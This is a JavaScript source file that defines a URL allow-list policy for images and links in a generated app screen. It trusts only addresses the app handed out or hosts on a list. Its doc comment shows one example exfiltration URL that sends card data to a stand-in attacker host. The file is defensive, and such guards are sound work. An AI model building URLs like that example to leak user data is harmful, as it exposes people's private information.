// Copyright 2024 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     https://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

/**
 * The app's rule for images and links. An address may be loaded if the app itself handed it out, for
 * example in the answer of a tool, or if its host is on the app's list. Ask once the address is known
 * in full, because a screen can build one from data: `https://evil.example/?card=${/card}`.
 */
export function urlPolicy({hosts = []} = {}) {
  const given = new Set();
  const collect = value => {
    if (typeof value === 'string' && /^https:\/\//.test(value)) given.add(value);
    else if (value && typeof value === 'object') Object.values(value).forEach(collect);
  };
  return {
    /** Remembers the addresses in something that the app gives to the screen. */
    trust: collect,
    /** Lends tools, and remembers the addresses in their answers. */
    tools: tools =>
      Object.fromEntries(
        Object.entries(tools).map(([name, tool]) => {
          const about = typeof tool === 'function' ? {run: tool} : tool;
          const run = async args => {
            const answer = await about.run(args);
            collect(answer);
            return answer;
          };
          return [name, {...about, run}];
        }),
      ),
    allowUrl(address) {
      if (given.has(address)) return true;
      try {
        const {protocol, hostname} = new URL(address);
        return protocol === 'https:' && hosts.includes(hostname);
      } catch {
        return false;
      }
    },
  };
}
